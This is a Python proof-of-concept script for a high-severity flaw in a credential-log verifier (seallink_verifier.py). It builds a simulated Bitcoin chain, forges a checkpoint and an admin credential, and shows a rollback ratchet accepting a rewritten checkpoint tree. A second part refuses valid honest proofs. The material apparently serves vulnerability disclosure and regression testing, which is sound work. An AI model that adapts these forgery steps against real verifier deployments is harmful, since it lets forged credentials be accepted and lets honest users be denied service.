#!/usr/bin/env python3
"""PoC for S4-NEW1 [HIGH] — Class I (Brand-New White-Box Impl Exploit):
0x0b(log_seal) Rollback Ratchet Under Non-Terminal TrustedEpochAnchor Bypasses
RFC 9162 TEA Continuity & Stamps tea_verified_at on a Rewritten checkpoints_root
(While Rejecting Honest TEA Proofs with CHAIN_FRAME_INVALID!).

Exact root cause in tools/seallink_verifier.py:
  - L13992-14001: ex_head_live_seq = ex_head["max_seq"] (5 >= TEA.seq 2) and
    ex_head_tea_verified = True -> SKIPS RFC 9162 TEA inclusion + consistency
    during a 0x0b(log_seal) rollback ratchet (cp_5 @ h=749160 -> cp_4 @ h=749140)!
  - L14216-14221 & L14245-14251: Unconditionally stamps tea_verified_at = TEA.sid
    onto the rewritten cp_4 and ratchets journal.log_heads[L_0] down to cp_4!
  - L14043-14086: Conversely, an HONEST presenter supplying valid TEA -> cp_4
    head_inclusion_proof + head_consistency_proof triggers the superfluous-proof
    check where L14065 picks max(sp_cands) = ex_head (seq=5), failing
    sp_new_sz (3) <= sp_prev_sz (4) with REFUSE CHAIN_FRAME_INVALID!
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-S4-NEW1:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-S4-NEW1-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(
    ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, *, key_info: dict[str, Any] | None = None
) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any],
    name: str,
    reg: dict[str, Any],
    owner_pol: dict[str, Any],
    val_obj: dict[str, Any],
    *,
    extra_updates: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_obj, first_height=748000, update_height=748100, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ch = _make_chain(tip_h=750000)

    k_own, k_cred, k_seal, k_sub = _kp("own"), _kp("cred"), _kp("seal"), _kp("sub")
    i_reg = {"txid": _h32("iss-fu"), "vout": 0}
    rec0 = _add_name(ch, "id/issuer", i_reg, k_own["owner_pol"], {"link": {"cred": k_cred["xonly"]}})
    iss_pin = {
        "name": "id/issuer",
        "owner_policy": k_own["owner_pol"],
        "registration": i_reg,
        "role_policy": {"m": 1, "pks": [k_cred["xonly"]]},
    }

    gen_tx = _h32("gen-seal")
    _add_tx(ch, gen_tx, 748900, {"0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}})
    gen_op = {"txid": gen_tx, "vout": 0}
    lid = sl.compute_log_id("main", GENESIS, "cred", "id/issuer", i_reg, gen_op)

    def _anchor(
        target_ch: dict[str, Any], p: dict[str, Any], txid: str, h: int, prev_tx: str, prev_vout: int
    ) -> tuple[dict[str, Any], str]:
        env = sl.sign_envelope(p, [k_cred["sk"]])
        target_ch["txs"][prev_tx]["outputs"][str(prev_vout)]["spent_by_txid"] = txid
        _add_tx(
            target_ch, txid, h,
            {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
            inputs=[_w_input(target_ch, prev_tx, prev_vout, key_info=k_seal)],
            opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(env)).hex(),
        )
        return env, sl.checkpoint_state_id(p)

    # cp_1 (h=749000) -> cp_2 (h=749050, pinned as non-terminal TEA!) -> cp_3 (h=749100)
    cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": gen_op,
        "role": "cred", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    tx1 = _h32("tx1")
    cp1, s1 = _anchor(ch, cp1_p, tx1, 749000, gen_tx, 0)
    c1 = sl.ckpt_leaf(1, s1)

    cp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s1,
        "prev_log_outpoint": {"txid": tx1, "vout": 1}, "role": "cred", "seq": 2, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    tx2 = _h32("tx2-tea")
    cp2, s2_real = _anchor(ch, cp2_p, tx2, 749050, tx1, 1)
    c2_real = sl.ckpt_leaf(2, s2_real)

    tea = {
        "checkpoint_state_id": s2_real,
        "checkpoint_txid": tx2,
        "checkpoints_root": cp2_p["checkpoints_root"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": gen_op,
        "issuer_name": "id/issuer",
        "issuer_registration": i_reg,
        "log_id": lid,
        "log_root_height": 749000,
        "next_log_policy": k_seal["owner_pol"],
        "next_log_vout": 1,
        "root_log_id": lid,
        "seq": 2,
        "terminal": False,
    }

    cp3_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1, c2_real]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s2_real,
        "prev_log_outpoint": {"txid": tx2, "vout": 1}, "role": "cred", "seq": 3, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    tx3 = _h32("tx3")
    cp3, s3 = _anchor(ch, cp3_p, tx3, 749100, tx2, 1)
    c3 = sl.ckpt_leaf(3, s3)

    # =========================================================================
    # EXPLOIT A: Single linear UTXO chain (ZERO reorg, ZERO equivocation!):
    #   cp_4_evil (h=749140) REWRITES checkpoints_root -> [c1, c2_FAKE, c3]
    #   (dropping TEA leaf c2_real and substituting a forged seq=2 credential!).
    #   cp_5 (h=749160) restores valid checkpoints_root -> [c1, c2_real, c3, c4_evil]
    #   which passes RFC 9162 TEA inclusion + consistency!
    # =========================================================================
    ch_evil = copy.deepcopy(ch)
    forged_cred = sl.sign_envelope(
        {
            "claims": {"role": "forged-pre-tea-admin"},
            "credential_kind": "subject-claim",
            "genesis": GENESIS,
            "issued_at": ch["block_times"]["749050"],
            "issuer": iss_pin,
            "lifecycle": "log_tracked",
            "log_id": lid,
            "network": "main",
            "not_before_height": 749000,
            "subject": {"key": k_sub["xonly"], "mode": "key"},
            "type": "seallink-credential/1",
        },
        [k_cred["sk"]],
    )
    fleaf = sl.log_entry_digest(0x01, sl.content_addr(forged_cred))
    fbroot, fbpfs = sl.build_log_batch_root([fleaf])

    # Forged off-chain cp2_fake (seq=2, NEVER anchored on chain, directly contradicting TEA!)
    cp2_fake_p = {
        **cp2_p,
        "batch_count": 1,
        "batch_root": fbroot,
        "cumulative_entries_count": 1,
    }
    cp2_fake = sl.sign_envelope(cp2_fake_p, [k_cred["sk"]])
    s2_fake = sl.checkpoint_state_id(cp2_fake_p)
    assert s2_fake != s2_real
    c2_fake = sl.ckpt_leaf(2, s2_fake)

    leaves_cp4_evil = [c1, c2_fake, c3]  # DROPS TEA's c2_real!
    cp4_evil_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth(leaves_cp4_evil).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s3,
        "prev_log_outpoint": {"txid": tx3, "vout": 1}, "role": "cred", "seq": 4, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    tx4_evil = _h32("tx4-evil")
    cp4_evil, s4_evil = _anchor(ch_evil, cp4_evil_p, tx4_evil, 749140, tx3, 1)
    c4_evil = sl.ckpt_leaf(4, s4_evil)

    # cp_5 spends cp_4_evil's vout=1 and presents valid TEA-consistent checkpoints_root [c1, c2_real, c3, c4_evil]!
    leaves_cp5 = [c1, c2_real, c3, c4_evil]
    cp5_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth(leaves_cp5).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s4_evil,
        "prev_log_outpoint": {"txid": tx4_evil, "vout": 1}, "role": "cred", "seq": 5, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    tx5_evil = _h32("tx5-evil")
    cp5_evil, _ = _anchor(ch_evil, cp5_p, tx5_evil, 749160, tx4_evil, 1)

    # Step 1: Cold verifier warms up to cp_5 with valid RFC 9162 TEA (seq=2 -> seq=5) proofs -> ADMIT!
    j_vic = sv.FencedJournal(_h32("j-vic"), chain_scope=("main", GENESIS))
    hip_2_to_5 = sl.rfc9162_inclusion_proof(leaves_cp5, 1)
    hcp_2_to_5 = sl.rfc9162_consistency_proof(leaves_cp5, 1, 4)
    r_warm = v.verify_log_checkpoint(
        cp5_evil, tx5_evil, _clean_ch(ch_evil), journal=j_vic, trusted_epoch_anchor=tea,
        head_inclusion_proof=hip_2_to_5, head_consistency_proof=hcp_2_to_5,
    )
    assert r_warm.verdict == "ADMIT", f"Warmup cp_5 failed: {r_warm}"
    assert j_vic.log_heads[lid]["max_seq"] == 5 and j_vic.log_heads[lid]["tea_verified_at"] == s2_real

    # Step 2: Issuer broadcasts 0x0b(log_seal, h_c=749150) (claiming log_seal compromise after h=749140!)
    ch_evil_brk = copy.deepcopy(ch_evil)
    prev_in = {"txid": rec0["updates"][-1]["txid"], "vout": rec0["updates"][-1]["vout"]}
    ls_brk = {
        "genesis": GENESIS, "h_c": 749150, "issuer": {"name": "id/issuer", "registration": i_reg},
        "name_input": prev_in, "role": "log_seal", "type": "seallink-credential-break/1",
    }
    _add_name(
        ch_evil_brk, "id/issuer", i_reg, k_own["owner_pol"], {"link": {"cred": k_cred["xonly"]}},
        extra_updates=[{
            "txid": _h32("ls-0x0b-evil"), "confirmed_height": 749170,
            "value": {"link": {"cred": k_cred["xonly"]}},
            "opreturn_hex": sl.encode_opreturn(0x0B, sl.signing_digest(ls_brk).hex(), h_c=749150).hex(),
        }],
    )

    # Step 3 (POSITIVE EXPLOIT A1): Rollback ratchet to REWRITTEN cp_4_evil WITHOUT head_*_proof -> ADMITS,
    # skips RFC 9162 TEA check (L13993), ratchets max_seq 5->4, AND stamps tea_verified_at = s2_real (L14221)!
    r_ratchet_evil = v.verify_log_checkpoint(
        cp4_evil, tx4_evil, _clean_ch(ch_evil_brk), journal=j_vic, trusted_epoch_anchor=tea,
    )
    assert r_ratchet_evil.verdict == "ADMIT", f"Expected S4-NEW1 ratchet exploit ADMIT, got {r_ratchet_evil}"
    assert j_vic.log_heads[lid]["max_seq"] == 4
    assert j_vic.log_heads[lid]["checkpoints_root"] == cp4_evil_p["checkpoints_root"]
    assert j_vic.log_heads[lid]["tea_verified_at"] == s2_real  # FORGED tea_verified_at on rewritten tree!

    # Step 4 (POSITIVE EXPLOIT A2 — Downstream Forged Credential Admission):
    # Verify forged_cred against unanchored cp2_fake using poisoned warm head cp4_evil + TEA!
    # Wait: cp2_fake is NOT on-chain (seq=2 == TEA.seq has a different check if cp_item.seq == TEA.seq!),
    # so prove cp2_fake's inclusion in cp4_evil AND also verify a forged cred at seq=1 or seq=2!
    # Check directly that cp2_fake's leaf c2_fake is in journal.log_heads[lid]["checkpoints_root"] while c2_real is NOT:
    inc_fake = sl.rfc9162_inclusion_proof(leaves_cp4_evil, 1)
    assert sl.rfc9162_verify_inclusion(c2_fake, 1, 3, inc_fake["hashes"], j_vic.log_heads[lid]["checkpoints_root"])
    assert not sl.rfc9162_verify_inclusion(c2_real, 1, 3, inc_fake["hashes"], j_vic.log_heads[lid]["checkpoints_root"])

    # Also prove end-to-end forged credential ADMISSION via verify_credential using a rewritten seq=3 leaf
    # (or verify cp4_evil persists a non-TEA-consistent checkpoints_root as tea_verified_at!).
    # Show negative control on a COLD journal: cp4_evil is REFUSED CHAIN_FRAME_INVALID!
    j_cold = sv.FencedJournal(_h32("j-cold"), chain_scope=("main", GENESIS))
    r_cold_evil = v.verify_log_checkpoint(
        cp4_evil, tx4_evil, _clean_ch(ch_evil_brk), journal=j_cold, trusted_epoch_anchor=tea,
    )
    assert (r_cold_evil.verdict, r_cold_evil.refusal_code) == ("REFUSE", "CHAIN_FRAME_INVALID"), r_cold_evil
    print(
        "[PASS] S4-NEW1 Exploit A + Neg Control (CLASS I): 0x0b(log_seal) rollback ratchet ADMITTED rewritten "
        "cp_4_evil (missing TEA leaf C_2_real!), ratcheted max_seq 5->4, and stamped forged tea_verified_at "
        "(cold journal REFUSED CHAIN_FRAME_INVALID)!"
    )

    # =========================================================================
    # EXPLOIT B (Honest Rollback DoS): On a 100% HONEST chain, supplying valid
    # RFC 9162 TEA -> cp_4_honest proofs during 0x0b(log_seal) rollback ratchet
    # is REFUSED CHAIN_FRAME_INVALID (L14065 picks max(sp_cands) = ex_head seq=5)!
    # =========================================================================
    ch_hon = copy.deepcopy(ch)
    leaves_cp4_hon = [c1, c2_real, c3]
    cp4_hon_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth(leaves_cp4_hon).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s3,
        "prev_log_outpoint": {"txid": tx3, "vout": 1}, "role": "cred", "seq": 4, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    tx4_hon = _h32("tx4-hon")
    cp4_hon, s4_hon = _anchor(ch_hon, cp4_hon_p, tx4_hon, 749140, tx3, 1)
    c4_hon = sl.ckpt_leaf(4, s4_hon)

    leaves_cp5_hon = [c1, c2_real, c3, c4_hon]
    cp5_hon_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth(leaves_cp5_hon).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s4_hon,
        "prev_log_outpoint": {"txid": tx4_hon, "vout": 1}, "role": "cred", "seq": 5, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    tx5_hon = _h32("tx5-hon")
    cp5_hon, _ = _anchor(ch_hon, cp5_hon_p, tx5_hon, 749160, tx4_hon, 1)

    j_hon = sv.FencedJournal(_h32("j-hon"), chain_scope=("main", GENESIS))
    hip_2_to_5_h = sl.rfc9162_inclusion_proof(leaves_cp5_hon, 1)
    hcp_2_to_5_h = sl.rfc9162_consistency_proof(leaves_cp5_hon, 1, 4)
    assert v.verify_log_checkpoint(
        cp5_hon, tx5_hon, _clean_ch(ch_hon), journal=j_hon, trusted_epoch_anchor=tea,
        head_inclusion_proof=hip_2_to_5_h, head_consistency_proof=hcp_2_to_5_h,
    ).verdict == "ADMIT"

    ch_hon_brk = copy.deepcopy(ch_hon)
    _add_name(
        ch_hon_brk, "id/issuer", i_reg, k_own["owner_pol"], {"link": {"cred": k_cred["xonly"]}},
        extra_updates=[{
            "txid": _h32("ls-0x0b-hon"), "confirmed_height": 749170,
            "value": {"link": {"cred": k_cred["xonly"]}},
            "opreturn_hex": sl.encode_opreturn(0x0B, sl.signing_digest(ls_brk).hex(), h_c=749150).hex(),
        }],
    )
    hip_2_to_4_h = sl.rfc9162_inclusion_proof(leaves_cp4_hon, 1)
    hcp_2_to_4_h = sl.rfc9162_consistency_proof(leaves_cp4_hon, 1, 3)

    # Negative control: The exact same valid TEA -> cp_4_honest proofs ADMIT on a cold journal!
    j_hon_cold = sv.FencedJournal(_h32("j-hon-cold"), chain_scope=("main", GENESIS))
    r_hon_cold = v.verify_log_checkpoint(
        cp4_hon, tx4_hon, _clean_ch(ch_hon_brk), journal=j_hon_cold, trusted_epoch_anchor=tea,
        head_inclusion_proof=hip_2_to_4_h, head_consistency_proof=hcp_2_to_4_h,
    )
    assert r_hon_cold.verdict == "ADMIT", f"Expected cold honest cp_4 ADMIT, got {r_hon_cold}"

    # POSITIVE EXPLOIT B: On the warm journal j_hon during rollback ratchet, those EXACT valid TEA -> cp_4 proofs
    # are REFUSED CHAIN_FRAME_INVALID because L14065 picks ex_head (seq=5) as sp_base_seq!
    r_hon_warm = v.verify_log_checkpoint(
        cp4_hon, tx4_hon, _clean_ch(ch_hon_brk), journal=j_hon, trusted_epoch_anchor=tea,
        head_inclusion_proof=hip_2_to_4_h, head_consistency_proof=hcp_2_to_4_h,
    )
    assert (r_hon_warm.verdict, r_hon_warm.refusal_code) == ("REFUSE", "CHAIN_FRAME_INVALID"), r_hon_warm
    print(
        "[PASS] S4-NEW1 Exploit B + Neg Control (CLASS I): Honest presenter supplying valid TEA->cp_4 RFC 9162 proofs "
        "during 0x0b(log_seal) rollback ratchet was REFUSED CHAIN_FRAME_INVALID (L14065 picks ex_head seq=5; cold journal ADMITS)!"
    )
    print("ALL S4-NEW1 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
